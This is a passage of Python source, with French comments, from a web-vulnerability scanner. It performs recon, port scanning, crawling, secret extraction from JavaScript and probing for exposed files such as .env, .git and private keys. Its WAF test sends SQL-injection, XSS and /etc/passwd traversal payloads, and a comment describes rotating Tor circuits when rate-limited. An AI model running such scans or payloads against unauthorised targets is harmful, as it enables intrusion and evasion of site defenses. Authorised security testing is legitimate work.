        # Formulation reconnue par _429_RE côté penforge (runner.run()) : déclenche la rotation
        # automatique du circuit Tor loué pour cette étape.
        log_warn(f"HTTP 429 rate limit — attente {wait}s")
        self._adaptive_delay = max(self._adaptive_delay, 1.0)
        time.sleep(wait)

    def _track_timing(self, elapsed):
        self._request_times.append(elapsed)
        if len(self._request_times) > 100:
            self._request_times = self._request_times[-50:]

    @property
    def avg_time(self):
        return sum(self._request_times)/len(self._request_times) if self._request_times else 0

    def calibrate_404(self, base_url):
        sizes, hashes, bodies = [], [], []
        for fake in ["xyznotexist_8k2m","fakepage_q9w3","nope_z4x7c1","test_xxxx_404"]:
            r = self.get(f"{base_url}/{fake}", timeout=8, retries=0)
            if r:
                sizes.append(r["size"])
                hashes.append(hashlib.md5(r["body"][:2000].encode()).hexdigest())
                bodies.append(r["body"][:500].lower())
        # Extraire les mots communs des pages 404 (pour détection sémantique)
        common_words = set()
        if len(bodies) >= 2:
            words_sets = [set(re.findall(r'\w{4,}', b)) for b in bodies]
            common_words = set.intersection(*words_sets) if words_sets else set()

        self._baseline_404 = {
            "min": min(sizes)-200 if sizes else 0,
            "max": max(sizes)+200 if sizes else 0,
            "hashes": set(hashes),
            "common_words": common_words,
        }
        return self._baseline_404

    def is_real(self, resp):
        if not resp or not resp.get("body") or resp["size"] < 5: return False
        if resp["status"] in (404,410,500,501,502,503): return False
        body = resp["body"]; lower = body.lower()[:1000]; size = resp["size"]

        # Soft 404 sémantique
        fp = ["page not found","404","not found","does not exist","error 404",
              "page introuvable","nothing here","no encontrada"]
        if resp["status"] == 200 and sum(1 for w in fp if w in lower) >= 2:
            return False

        if self._baseline_404:
            bl = self._baseline_404
            h = hashlib.md5(body[:2000].encode()).hexdigest()
            if h in bl["hashes"]: return False
            if bl["min"] <= size <= bl["max"]:
                # Vérification sémantique : si >60% des mots communs 404 sont présents
                if bl["common_words"]:
                    page_words = set(re.findall(r'\w{4,}', lower[:500]))
                    overlap = len(bl["common_words"] & page_words) / len(bl["common_words"]) if bl["common_words"] else 0
                    if overlap > 0.6: return False
        return True


# ══════════════════════════════════════════════════════════════════
# MODULE 1 — RECON INTELLIGENT
# ══════════════════════════════════════════════════════════════════
def mod_recon(state, http, tor):
    log_section("MODULE 1 — Reconnaissance Intelligente")

    # DNS
    log_sub("DNS & Reverse")
    try:
        for info in socket.getaddrinfo(state.domain, None):
            ip = info[4][0]
            fam = "IPv4" if info[0]==socket.AF_INET else "IPv6"
            log_ok(f"{fam}: {ip}")
            try:
                host = socket.gethostbyaddr(ip)
                log_ok(f"  PTR → {host[0]}")
            except Exception: pass
    except Exception as e: log_fail(f"DNS: {e}")

    # TLS
    log_sub("Certificat TLS")
    try:
        ctx = ssl.create_default_context()
        with ctx.wrap_socket(socket.socket(), server_hostname=state.domain) as s:
            s.settimeout(5); s.connect((state.domain, 443))
            cert = s.getpeercert()
        subj = dict(x[0] for x in cert.get("subject",[]))
        issuer = dict(x[0] for x in cert.get("issuer",[]))
        sans = [v for t,v in cert.get("subjectAltName",[]) if t=="DNS"]
        log_ok(f"CN: {subj.get('commonName','N/A')} | Émetteur: {issuer.get('organizationName','N/A')}")
        log_ok(f"Expire: {cert.get('notAfter','N/A')}")
        # Vérif expiration
        try:
            exp = datetime.strptime(cert["notAfter"], "%b %d %H:%M:%S %Y %Z")
            days_left = (exp.replace(tzinfo=timezone.utc) - datetime.now(timezone.utc)).days
            if days_left < 30:
                state.add(Finding("MOYEN","recon","Certificat expire bientôt",
                                  f"{days_left} jours restants", url=f"https://{state.domain}:443"))
            elif days_left < 0:
                state.add(Finding("HAUT","recon","Certificat expiré !", url=f"https://{state.domain}:443"))
        except Exception: pass
        state.subdomains = sorted(set(s for s in sans if s.endswith(state.domain) and "*" not in s))
        log_ok(f"SANs: {len(sans)} domaines")
    except Exception as e: log_fail(f"TLS: {e}")

    # Fingerprint
    log_sub("Fingerprinting")
    resp = http.get(state.base_url)
    if not resp: log_fail("Cible injoignable"); return

    headers = resp["headers"]; body = resp["body"]
    _fingerprint_tech(state, headers, body)

    # Cookies
    for k,v in headers.items():
        if k.lower() == "set-cookie":
            _analyze_cookie(state, v)

    # WAF
    log_sub("Détection WAF")
    _detect_waf(state, http)

    # crt.sh
    log_sub("Sous-domaines (crt.sh)")
    try:
        r = http.get(f"https://crt.sh/?q=%25.{state.domain}&output=json", timeout=15)
        if r and r["body"]:
            data = json.loads(r["body"])
            subs = set()
            for e in data:
                for n in e.get("name_value","").split("\n"):
                    n = n.strip().lower()
                    if n.endswith(state.domain) and "*" not in n: subs.add(n)
            state.subdomains = sorted(set(state.subdomains) | subs)
            log_ok(f"{len(state.subdomains)} sous-domaines")
    except Exception: log_warn("crt.sh indisponible")

    # Subdomain takeover check
    if state.subdomains:
        log_sub("Subdomain Takeover Check")
        _check_takeover(state, http)

    # Port scan (pure Python — pas de dépendance nmap)
    log_sub("Port Scan")
    ports = [21,22,25,53,80,443,993,3000,3306,5000,5432,6379,
             8000,8080,8443,8888,9200,9443,27017]

    # Service signatures pour banner grabbing
    KNOWN_SERVICES = {
        21:"ftp",22:"ssh",25:"smtp",53:"dns",80:"http",443:"https",
        993:"imaps",3000:"dev-http",3306:"mysql",5000:"dev-http",
        5432:"postgresql",6379:"redis",8000:"http-alt",8080:"http-proxy",
        8443:"https-alt",8888:"http-alt",9200:"elasticsearch",
        9443:"https-alt",27017:"mongodb"
    }

    def _scan(p):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            if s.connect_ex((state.domain, p)) != 0:
                s.close(); return None
            # Banner grab
            svc = KNOWN_SERVICES.get(p, "unknown")
            banner = ""
            try:
                if p not in (80, 443, 8080, 8443):  # Skip HTTP ports
                    s.settimeout(2)
                    s.send(b"\r\n")
                    banner = s.recv(256).decode(errors="replace").strip()
            except Exception: pass
            s.close()
            # Extract version from banner
            version = ""
            if banner:
                ver_m = re.search(r"(\d+\.\d+[\.\d]*)", banner)
                if ver_m: version = ver_m.group(1)
                # Identify service from banner
                bl = banner.lower()
                if "ssh" in bl: svc = "ssh"
                elif "ftp" in bl: svc = "ftp"
                elif "smtp" in bl: svc = "smtp"
                elif "redis" in bl: svc = "redis"
                elif "mysql" in bl or "mariadb" in bl: svc = "mysql"
                elif "postgresql" in bl: svc = "postgresql"
                elif "elastic" in bl: svc = "elasticsearch"
                elif "mongo" in bl: svc = "mongodb"
            # Extract actual software name from banner (more precise than service label)
            software = svc
            banner_upper = banner.upper()
            for sw in ["ProFTPD","vsftpd","Pure-FTPd","FileZilla",
                       "OpenSSH","Dropbear","TinySSH",
                       "Postfix","Exim","Sendmail","Dovecot",
                       "Redis","Elasticsearch","MongoDB","MariaDB"]:
                if sw.upper() in banner_upper:
                    software = sw
                    break
            return (p, svc, banner[:80], version, software)
        except Exception:
            return None

    with ThreadPoolExecutor(max_workers=50) as pool:
        for result in filter(None, pool.map(_scan, ports)):
            p, svc, banner, version, software = result
            info = f"{banner}" if banner else ""
            state.open_ports.append({"port":p, "service":svc, "info":info})
            log_ok(f"Port {p}/tcp — {svc}" + (f" ({banner[:60]})" if banner else ""))
            if version:
                state.technologies.append(TechFingerprint(software, version, 85))


def _fingerprint_tech(state, headers, body):
    """Fingerprinting profond avec extraction de version."""
    h_lower = {k.lower():v for k,v in headers.items()}

    # Server header
    server = h_lower.get("server","")
    state.server_header = server
    if server:
        state.technologies.append(TechFingerprint("Server", server, 90))
        if "nginx" in server.lower():
            ver = re.search(r"nginx/([\d.]+)", server, re.I)
            if ver: state.technologies.append(TechFingerprint("Nginx", ver.group(1), 95))
        if "apache" in server.lower():
            ver = re.search(r"apache/([\d.]+)", server, re.I)
            if ver: state.technologies.append(TechFingerprint("Apache", ver.group(1), 95))
        if "iis" in server.lower():
            state.is_dotnet = True
            ver = re.search(r"iis/([\d.]+)", server, re.I)
            if ver: state.technologies.append(TechFingerprint("IIS", ver.group(1), 95))

    xpb = h_lower.get("x-powered-by","")
    if xpb:
        state.technologies.append(TechFingerprint("X-Powered-By", xpb, 90))
        if "php" in xpb.lower():
            state.is_php = True
            ver = re.search(r"PHP/([\d.]+)", xpb, re.I)
            if ver: state.technologies.append(TechFingerprint("PHP", ver.group(1), 95))
        if "express" in xpb.lower(): state.is_node = True
        if "asp" in xpb.lower(): state.is_dotnet = True

    # Body patterns avec version
    tech_patterns = [
        (r"wp-content|wp-includes", "WordPress", None, True),
        (r'<meta name="generator" content="WordPress ([\d.]+)"', "WordPress", 1, True),
        (r"Drupal\s*([\d.]+)?", "Drupal", 1, True),
        (r"Joomla!\s*([\d.]+)?", "Joomla", 1, True),
        (r'<meta name="generator" content="([^"]+)"', "CMS-Generator", 1, False),
        (r"react\.production|__NEXT_DATA__|_next/static", "React/Next.js", None, False),
        (r"ng-version=\"([\d.]+)\"", "Angular", 1, False),
        (r"vue[/.\-]([\d.]+)", "Vue.js", 1, False),
        (r"jquery[\-/]([\d.]+)", "jQuery", 1, False),
        (r"bootstrap[/.\-]([\d.]+)", "Bootstrap", 1, False),
        (r"laravel|csrf-token.*content", "Laravel", None, False),
        (r"csrfmiddlewaretoken", "Django", None, False),
        (r"__VIEWSTATE|__EVENTTARGET", "ASP.NET WebForms", None, False),
        (r"Spring|org\.springframework", "Spring", None, False),
        (r"Ruby on Rails|turbolinks", "Rails", None, False),
        (r"Flask|Werkzeug", "Flask", None, False),
    ]

    for pat, name, ver_group, is_cms in tech_patterns:
        m = re.search(pat, body, re.I)
        if not m: m = re.search(pat, str(headers), re.I)
        if m:
            version = m.group(ver_group) if ver_group and ver_group <= len(m.groups()) else ""
            state.technologies.append(TechFingerprint(name, version or "", 70 if not version else 85))
            if is_cms and not state.cms: state.cms = name
            if name == "WordPress": state.is_wordpress = True; state.is_php = True
            if name in ("Laravel","Drupal","Joomla"): state.is_php = True
            if name in ("Django","Flask"): state.is_python = True
            if name == "Spring": state.is_java = True
            if name in ("React/Next.js","Vue.js","Angular"): state.is_node = True

    # Log
    seen = set()
    for t in state.technologies:
        key = f"{t.name} {t.version}".strip()
        if key not in seen:
            seen.add(key)
            ver = f" v{t.version}" if t.version else ""
            log_ok(f"{t.name}{ver} (confiance: {t.confidence}%)")


def _analyze_cookie(state, cookie_str):
    """Analyse la sécurité des cookies."""
    parts = cookie_str.split(";")
    name = parts[0].split("=")[0].strip() if parts else ""
    flags = cookie_str.lower()

    issues = []
    if "secure" not in flags:
        issues.append("Secure manquant")
    if "httponly" not in flags:
        issues.append("HttpOnly manquant")
    if "samesite" not in flags:
        issues.append("SameSite manquant")

    if issues:
        sev = "HAUT" if name.lower() in ("session","sessionid","phpsessid",
              "jsessionid","csrf","token","auth") else "MOYEN"
        state.add(Finding(sev, "cookie",
            f"Cookie '{name}' non sécurisé",
            ", ".join(issues),
            url=state.base_url,
            remediation="Ajouter Secure; HttpOnly; SameSite=Strict"))


def _detect_waf(state, http):
    """Détection WAF avancée avec test de réaction."""
    waf_sigs = {
        "Cloudflare": ["cf-ray","__cfduid","cf-cache-status"],
        "AWS WAF/CloudFront": ["x-amz-cf-id","x-amzn-requestid"],
        "Akamai": ["x-akamai","akamai-grn"],
        "Sucuri": ["x-sucuri-id","sucuri"],
        "Incapsula/Imperva": ["x-cdn","incap_ses","visid_incap"],
        "ModSecurity": ["mod_security"],
        "F5 BIG-IP": ["bigipserver"],
        "Varnish": ["x-varnish","via.*varnish"],
    }

    # Test 1: headers normaux
    r = http.get(state.base_url)
    if not r: return
    all_h = " ".join(f"{k}:{v}" for k,v in r["headers"].items()).lower()

    for waf, sigs in waf_sigs.items():
        for sig in sigs:
            if re.search(sig, all_h, re.I):
                state.waf_detected = waf
                log_warn(f"WAF détecté: {X.R}{waf}{X.W}")
                break
        if state.waf_detected: break

    # Test 2: payload malicieux pour mesurer l'agressivité
    malicious_paths = [
        "/?id=1' OR 1=1--",
        "/<script>alert(1)</script>",
        "/../../../etc/passwd",
    ]
    blocked = 0
    for path in malicious_paths:
        r2 = http.get(f"{state.base_url}{path}", timeout=8, retries=0)
        if r2 and (r2["status"] == 403 or http._is_blocked(r2)):
            blocked += 1

    state.waf_aggressiveness = int(blocked / len(malicious_paths) * 10)
    if blocked and not state.waf_detected:
        state.waf_detected = "Unknown WAF"
        log_warn(f"WAF inconnu détecté (agressivité: {state.waf_aggressiveness}/10)")
    elif state.waf_detected:
        log_info(f"Agressivité WAF: {state.waf_aggressiveness}/10")

    if not state.waf_detected:
        log_ok("Aucun WAF détecté")

    state.add(Finding("INFO","recon",
        f"WAF: {state.waf_detected or 'Non détecté'} (agressivité: {state.waf_aggressiveness}/10)",
        url=state.base_url))


def _check_takeover(state, http):
    """Vérifie les possibilités de subdomain takeover."""
    takeover_sigs = {
        "GitHub Pages": "There isn't a GitHub Pages site here",
        "Heroku": "no-such-app.herokuapp.com",
        "AWS S3": "NoSuchBucket",
        "Shopify": "Sorry, this shop is currently unavailable",
        "Tumblr": "There's nothing here",
        "Zendesk": "Help Center Closed",
        "Fastly": "Fastly error: unknown domain",
        "Pantheon": "404 error unknown site",
        "Surge.sh": "project not found",
        "Fly.io": "404 Not Found.*fly.io",
    }

    subs_to_check = state.subdomains[:30]  # Limiter
    found = 0

    def _check(sub):
        for proto in ["https","http"]:
            try:
                r = http.get(f"{proto}://{sub}", timeout=8, retries=0)
                if r:
                    for service, sig in takeover_sigs.items():
                        if re.search(sig, r["body"], re.I):
                            return (sub, service)
            except Exception: pass
        # CNAME dangling
        try:
            import subprocess as sp
            r = sp.run(["dig","+short","CNAME",sub], capture_output=True, text=True, timeout=5)
            cname = r.stdout.strip()
            if cname:
                try: socket.gethostbyname(cname.rstrip("."))
                except socket.gaierror:
                    return (sub, f"CNAME dangling → {cname}")
        except Exception: pass
        return None

    with ThreadPoolExecutor(max_workers=10) as pool:
        for result in filter(None, pool.map(_check, subs_to_check)):
            sub, service = result
            found += 1
            state.add(Finding("CRITIQUE","takeover",
                f"Subdomain takeover possible: {sub}",
                f"Service: {service}",
                url=f"https://{sub}",
                remediation="Supprimer le DNS record ou réclamer la ressource"))

    if not found:
        log_ok("Pas de takeover détecté")


# ══════════════════════════════════════════════════════════════════
# MODULE 2 — CRAWLER INTELLIGENT
# ══════════════════════════════════════════════════════════════════
def mod_crawl(state, http, tor, max_pages=100, depth=3):
    log_section("MODULE 2 — Crawl Intelligent (concurrent)")

    visited = set()
    all_links = set()
    all_forms = []
    all_params = set()
    queue = deque([(state.base_url, 0)])
    queue_lock = threading.Lock()
    visited_lock = threading.Lock()

    log_info(f"Profondeur max: {depth} | Pages max: {max_pages} | Workers: 15")

    def _crawl_one(url, d):
        """Crawl a single page and return discovered links."""
        r = http.get(url, timeout=10, retries=1)
        if not r: return set(), set(), []

        body = r["body"]
        new_links = set()
        new_params = set()
        new_endpoints = []

        # Extraire les liens
        for m in re.finditer(r'(?:href|src|action)\s*=\s*["\']([^"\'#]+)', body, re.I):
            link = _normalize_url(m.group(1), state.base_url, state.domain)
            if link: new_links.add(link)

        # Liens dans le JS
        for m in re.finditer(r'["\']/(api/[^"\']+|v\d+/[^"\']+)["\']', body):
            path = m.group(1)
            api_url = f"{state.base_url}/{path}"
            new_links.add(api_url)
            state.discovered_api_paths.add(path)
            state.has_api = True

        # Extraire les formulaires
        for form_m in re.finditer(r'<form[^>]*>(.*?)</form>', body, re.I|re.DOTALL):
            form_html = form_m.group(0)
            action = re.search(r'action=["\']([^"\']*)["\']', form_html, re.I)
            method = re.search(r'method=["\']([^"\']*)["\']', form_html, re.I)
            inputs = re.findall(r'name=["\']([^"\']+)["\']', form_html, re.I)
            action_url = _normalize_url(action.group(1) if action else "", state.base_url, state.domain) or url
            ep = Endpoint(
                url=action_url,
                method=(method.group(1).upper() if method else "GET"),
                params=inputs,
                source=url,
                is_form=True,
            )
            new_endpoints.append(ep)
            new_params.update(inputs)

        # Extraire les paramètres des URLs — noms sanitisés uniquement
        for link in new_links:
            parsed = urllib.parse.urlparse(link)
            params = urllib.parse.parse_qs(parsed.query)
            new_params.update(k for k in params.keys()
                              if re.match(r'^[a-zA-Z_][a-zA-Z0-9_\-]{0,40}$', k))

        # Mots intéressants pour wordlist dynamique
        words = set(re.findall(r'/([a-zA-Z0-9_-]{3,30})(?:/|$|\?)', body))
        state.discovered_words.update(words)

        return new_links, new_params, new_endpoints

    # Concurrent BFS with ThreadPoolExecutor
    with ThreadPoolExecutor(max_workers=15) as pool:
        active_futures = {}

        while (queue or active_futures) and len(visited) < max_pages:
            # Submit new tasks from queue
            while queue and len(active_futures) < 15 and len(visited) + len(active_futures) < max_pages:
                url, d = queue.popleft()
                if url in visited or d > depth:
                    continue
                visited.add(url)
                fut = pool.submit(_crawl_one, url, d)
                active_futures[fut] = (url, d)

            if not active_futures:
                break

            # Wait for at least one to complete
            done_futs = set()
            try:
                for f in as_completed(active_futures, timeout=30):
                    done_futs.add(f)
                    url, d = active_futures[f]
                    try:
                        new_links, new_params, new_endpoints = f.result()
                        all_params.update(new_params)
                        state.endpoints.extend(new_endpoints)

                        for link in new_links:
                            parsed = urllib.parse.urlparse(link)
                            if parsed.netloc == state.domain or not parsed.netloc:
                                all_links.add(link)
                                if d < depth and link not in visited:
                                    queue.append((link, d + 1))
                    except Exception:
                        pass

                    if len(visited) % 10 == 0:
                        _console_print(f"\r  {X.DIM}Crawlé: {len(visited)} | Links: {len(all_links)} | "
                              f"Endpoints: {len(state.endpoints)} | Params: {len(all_params)}{X.W}",
                              end="", flush=True)
                    break  # Process one at a time then refill queue
            except TimeoutError:
                # Cancel stuck futures and continue with what we have
                for f in list(active_futures):
                    if f not in done_futs:
                        f.cancel()
                        done_futs.add(f)

            for f in done_futs:
                del active_futures[f]

    state.crawled_urls = visited
    state.discovered_params = all_params
    log_ok(f"Pages crawlées: {len(visited)}")
    log_ok(f"Liens découverts: {len(all_links)}")
    log_ok(f"Endpoints/formulaires: {len(state.endpoints)}")
    log_ok(f"Paramètres découverts: {len(all_params)}")
    if all_params:
        log_info(f"Params: {', '.join(sorted(all_params)[:30])}")
    log_ok(f"Mots pour wordlist dynamique: {len(state.discovered_words)}")

    if state.discovered_api_paths:
        log_ok(f"API paths trouvés dans le JS: {len(state.discovered_api_paths)}")
        for p in sorted(state.discovered_api_paths)[:15]:
            _console_print(f"       {X.CY}/{p}{X.W}")

    # ─── Analyse JS profonde ───
    log_sub("Analyse JavaScript profonde")
    main_resp = http.get(state.base_url, timeout=10, retries=1)
    main_body = main_resp["body"] if main_resp else ""
    _deep_js_analysis(state, http, main_body)


def _normalize_url(url, base_url, domain):
    if not url or url.startswith(("#","javascript:","mailto:","tel:")): return None
    if url.startswith("//"): url = "https:" + url
    elif url.startswith("/"): url = base_url + url
    elif not url.startswith("http"): url = base_url + "/" + url
    parsed = urllib.parse.urlparse(url)
    if parsed.netloc and domain not in parsed.netloc: return None
    return url.split("#")[0]


def _deep_js_analysis(state, http, main_body):
    """Extraction de secrets, endpoints, et infos sensibles depuis le JS."""
    js_urls = set()
    for m in re.finditer(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', main_body, re.I):
        src = m.group(1)
        if src.startswith("//"): src = "https:" + src
        elif src.startswith("/"): src = state.base_url + src
        elif not src.startswith("http"): src = state.base_url + "/" + src
        js_urls.add(src)

    contents = [("index", main_body)]
    for url in list(js_urls)[:40]:
        r = http.get(url, timeout=8, retries=0)
        if r: contents.append((url.split("/")[-1][:40], r["body"]))

    log_info(f"Analyse: page + {len(contents)-1} fichiers JS")

    # Secrets
    secret_pats = [
        (r"AKIA[0-9A-Z]{16}", "AWS Access Key", "CRITIQUE"),
        (r"(?:secret|password|passwd|pwd|token)\s*[:=]\s*['\"]([^'\"]{8,})['\"]", "Secret/Token", "HAUT"),
        (r"sk[-_]live[-_][a-zA-Z0-9]{24,}", "Stripe Secret", "CRITIQUE"),
        (r"ghp_[a-zA-Z0-9]{36}", "GitHub Token", "CRITIQUE"),
        (r"glpat-[a-zA-Z0-9\-]{20,}", "GitLab Token", "CRITIQUE"),
        (r"xox[baprs]-[a-zA-Z0-9\-]{10,}", "Slack Token", "HAUT"),
        (r"AIza[0-9A-Za-z_\-]{35}", "Google API Key", "HAUT"),
        (r"eyJ[a-zA-Z0-9_\-]{10,}\.eyJ[a-zA-Z0-9_\-]{10,}\.", "JWT", "MOYEN"),
        (r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----", "Private Key", "CRITIQUE"),
        (r"(?:mongodb(?:\+srv)?://)\S+", "MongoDB URI", "CRITIQUE"),
        (r"(?:postgres(?:ql)?://)\S+", "PostgreSQL URI", "CRITIQUE"),
        (r"(?:mysql://)\S+", "MySQL URI", "CRITIQUE"),
        (r"(?:redis://)\S+", "Redis URI", "HAUT"),
        (r"(?:amqp://)\S+", "RabbitMQ URI", "HAUT"),
        (r"sk-[a-zA-Z0-9]{32,}", "OpenAI API Key", "CRITIQUE"),
        (r"(?:Bearer\s+)[a-zA-Z0-9\-._~+/]+=*", "Bearer Token hardcodé", "HAUT"),
    ]
    fp = ["example","test","placeholder","xxx","your_","CHANGE","{{","process.env",
          "ENV[","getenv","os.environ","config.","import.meta"]

    # Endpoints dans le JS
    api_pats = [
        r'["\']/(api/[a-zA-Z0-9/_\-{}]+)["\']',
        r'["\']/(v\d+/[a-zA-Z0-9/_\-{}]+)["\']',
        r'fetch\(["\']([^"\']+)["\']',
        r'axios\.[a-z]+\(["\']([^"\']+)["\']',
        r'\.ajax\(\{[^}]*url:\s*["\']([^"\']+)',
        r'XMLHttpRequest[^;]*open\([^,]*,\s*["\']([^"\']+)',
    ]

    total_secrets = 0
    for source, content in contents:
        # Secrets
        for pat, label, sev in secret_pats:
            for m in re.finditer(pat, content):
                val = m.group(0)[:80]
                if any(x in val.lower() for x in fp): continue
                if len(val) < 10: continue
                total_secrets += 1
                masked = val[:15] + "..." + val[-4:] if len(val)>20 else val[:10]+"..."
                state.add(Finding(sev, "secret", f"{label} dans JS",
                    f"Source: {source}", masked, url=source))

        # API endpoints
        for pat in api_pats:
            for m in re.finditer(pat, content):
                path = m.group(1)
                if path.startswith("http") and state.domain not in path: continue
                if not path.startswith("/"): path = "/" + path
                state.discovered_api_paths.add(path.lstrip("/"))

    if total_secrets == 0:
        log_ok("Aucun secret dans le JS")


# ══════════════════════════════════════════════════════════════════
# MODULE 3 — HEADERS SECURITY
# ══════════════════════════════════════════════════════════════════
def mod_headers(state, http, tor):
    log_section("MODULE 3 — Audit Headers de Sécurité")
    resp = http.get(state.base_url, use_cache=True)
    if not resp: return

    h = {k.lower():v for k,v in resp["headers"].items()}

    checks = [
        ("strict-transport-security", "HAUT", "HSTS force HTTPS",
         "Strict-Transport-Security: max-age=63072000; includeSubDomains; preload"),
        ("content-security-policy", "HAUT", "CSP protection XSS",
         "Configurer une CSP restrictive"),
        ("x-frame-options", "MOYEN", "Protection clickjacking",
         "X-Frame-Options: DENY"),
        ("x-content-type-options", "MOYEN", "MIME sniffing",
         "X-Content-Type-Options: nosniff"),
        ("referrer-policy", "BAS", "Contrôle Referer",
         "Referrer-Policy: strict-origin-when-cross-origin"),
        ("permissions-policy", "BAS", "Permissions API",
         "Configurer Permissions-Policy"),
        ("cross-origin-opener-policy", "BAS", "Cross-origin isolation",
         "Cross-Origin-Opener-Policy: same-origin"),
    ]

    present = 0
    for hdr, sev, desc, fix in checks:
        val = h.get(hdr)
        if val:
            present += 1
            log_ok(f"{hdr}: {val[:80]}")
            # Analyse de la valeur
            if hdr == "content-security-policy":
                if "unsafe-inline" in val:
                    state.add(Finding("MOYEN","header","CSP unsafe-inline","Permet XSS inline",val[:100],
                        url=state.base_url))
                if "unsafe-eval" in val:
                    state.add(Finding("MOYEN","header","CSP unsafe-eval","Permet eval()",url=state.base_url))
                if "*" in val.split():
                    state.add(Finding("MOYEN","header","CSP wildcard","Politique trop permissive",
                        url=state.base_url))
            if hdr == "strict-transport-security" and "max-age=0" in val:
                state.add(Finding("HAUT","header","HSTS désactivé (max-age=0)",url=state.base_url))
        else:
            state.add(Finding(sev,"header",f"Manquant: {hdr}",desc,remediation=fix,url=state.base_url))

    # Info leak headers
    for hdr in ["server","x-powered-by","x-aspnet-version","x-generator","x-debug","x-backend-server","via"]:
        val = h.get(hdr)
        if val:
            state.add(Finding("BAS" if hdr=="server" else "MOYEN","header",
                f"Info leak: {hdr}={val}",remediation="Supprimer en production",url=state.base_url))

    score = int(present / len(checks) * 100)
    c = X.G if score>=70 else X.Y if score>=40 else X.R
    log_info(f"Score: {c}{score}%{X.W} ({present}/{len(checks)})")


# ══════════════════════════════════════════════════════════════════
# MODULE 4 — FICHIERS SENSIBLES (adaptatif)
# ══════════════════════════════════════════════════════════════════
def mod_sensitive(state, http, tor):
    log_section("MODULE 4 — Fichiers Sensibles (adaptatif)")

    paths = _smart_paths(state)
    log_info(f"{len(paths)} chemins (stack: {_stack_str(state)})")
    http.calibrate_404(state.base_url)
    http._bulk_mode = True

    _sev_downgrade = {"CRITIQUE":"HAUT","HAUT":"MOYEN","MOYEN":"BAS","BAS":"INFO","INFO":"INFO"}

    def _check(item):
        path, desc, sev = item
        r = http.get(f"{state.base_url}{path}", timeout=8, retries=0)
        if not r: return None
        status = r.get("status", 0)
        if status == 403:
            # Accès bloqué : le chemin existe mais le serveur protège le fichier.
            # Moins grave que si le fichier était lisible → downgrade d'un niveau.
            return (path, desc, _sev_downgrade.get(sev, sev), r["size"], status)
        if http.is_real(r):
            return (path, desc, sev, r["size"], status)
        return None

    with ThreadPoolExecutor(max_workers=25) as pool:
        futures = {pool.submit(_check, p): p for p in paths}
        done = 0
        for f in as_completed(futures):
            done += 1
            if done % 30 == 0:
                _console_print(f"\r  {X.DIM}[{done}/{len(paths)}]{X.W}", end="", flush=True)
            r = f.result()
            if r:
                path, desc, sev, size, status = r
                state.add(Finding(sev,"file",f"Fichier exposé: {path}",
                    f"{desc} | {size}B | HTTP {status}",
                    url=f"{state.base_url}{path}"))
    _console_print()
    http._bulk_mode = False

    # Directory Listing
    log_sub("Directory Listing Detection")
    _test_directory_listing(state, http)


def _smart_paths(state):
    """Wordlist adaptée à la stack + mots découverts par le crawler."""
    paths = [
        ("/.env","Variables d'environnement","CRITIQUE"),
        ("/.env.bak","Backup .env","CRITIQUE"),
        ("/.git/HEAD","Git exposé","CRITIQUE"),
        ("/.git/config","Git config","CRITIQUE"),
        ("/.htpasswd","htpasswd","CRITIQUE"),
        ("/backup.sql","Dump SQL","CRITIQUE"),
        ("/dump.sql","Dump SQL","CRITIQUE"),
        ("/id_rsa","Clé SSH privée","CRITIQUE"),
        ("/docker-compose.yml","Docker config","HAUT"),
        ("/swagger.json","Swagger","MOYEN"),
        ("/openapi.json","OpenAPI","MOYEN"),
        ("/graphql","GraphQL","MOYEN"),
        ("/graphiql","GraphiQL","HAUT"),
        ("/.DS_Store","DS_Store","MOYEN"),
        ("/error.log","Error log","MOYEN"),
        ("/debug.log","Debug log","MOYEN"),
        ("/package.json","package.json","MOYEN"),
        ("/composer.json","composer.json","MOYEN"),
        ("/phpmyadmin","phpMyAdmin","HAUT"),
        ("/adminer.php","Adminer","HAUT"),
        ("/server-status","Apache status","MOYEN"),
        ("/.well-known/security.txt","security.txt","INFO"),
        ("/robots.txt","robots.txt","INFO"),
    ]

    if state.is_wordpress:
        paths += [("/wp-config.php","WP config","CRITIQUE"),
                  ("/wp-config.php.bak","WP config backup","CRITIQUE"),
                  ("/wp-content/debug.log","WP debug","HAUT"),
                  ("/wp-json/wp/v2/users","WP users","MOYEN"),
                  ("/xmlrpc.php","XML-RPC","MOYEN"),
                  ("/wp-admin/install.php","WP install","HAUT")]
    if state.is_php:
        paths += [("/phpinfo.php","phpinfo()","HAUT"),
                  ("/config.php","Config PHP","HAUT"),
                  ("/config.php.bak","Config backup","CRITIQUE")]
    if state.is_java:
        paths += [("/actuator","Spring Actuator","HAUT"),
                  ("/actuator/env","Spring Env","CRITIQUE"),
                  ("/actuator/heapdump","Heap dump","CRITIQUE"),
                  ("/actuator/configprops","Spring config","HAUT"),
                  ("/WEB-INF/web.xml","web.xml","CRITIQUE")]
    if state.is_dotnet:
        paths += [("/web.config","ASP.NET config","HAUT"),
                  ("/appsettings.json","ASP.NET settings","HAUT"),
                  ("/elmah.axd","ELMAH","HAUT"),
                  ("/trace.axd","Trace","HAUT")]
    if state.is_python:
        paths += [("/settings.py","Django settings","HAUT"),
                  ("/__debug__/","Django debug","HAUT"),
                  ("/requirements.txt","Python deps","INFO")]

    # Ajouter les paths API découverts par le crawler
    for api_path in state.discovered_api_paths:
        paths.append((f"/{api_path}", f"API endpoint (crawlé)", "MOYEN"))

    return paths


def _stack_str(state):
    parts = []
    if state.cms: parts.append(state.cms)
    if state.is_php and "WordPress" not in (state.cms or ""): parts.append("PHP")
    if state.is_java: parts.append("Java")
    if state.is_dotnet: parts.append(".NET")
    if state.is_python: parts.append("Python")
    if state.is_node: parts.append("Node")
    return ", ".join(parts) or "Inconnu"


def _test_directory_listing(state, http):
    """Détecte les répertoires avec directory listing (autoindex) activé.

    Teste les répertoires courants et ceux découverts par le crawler.
    Vérifie la présence de signatures Apache/Nginx/IIS d'index listing.
    """
    # Répertoires courants à tester
    common_dirs = [
        "/images/", "/img/", "/uploads/", "/upload/", "/files/",
        "/assets/", "/static/", "/media/", "/css/", "/js/",
        "/backup/", "/backups/", "/data/", "/docs/", "/tmp/",
        "/logs/", "/log/", "/temp/", "/cache/", "/includes/",
        "/lib/", "/vendor/", "/fonts/", "/icons/", "/scripts/",
        "/src/", "/public/", "/private/", "/storage/", "/old/",
    ]

    # Ajouter les répertoires découverts par le crawler
    crawled_dirs = set()
    for url in state.crawled_urls:
        parsed = urllib.parse.urlparse(url)
        path = parsed.path
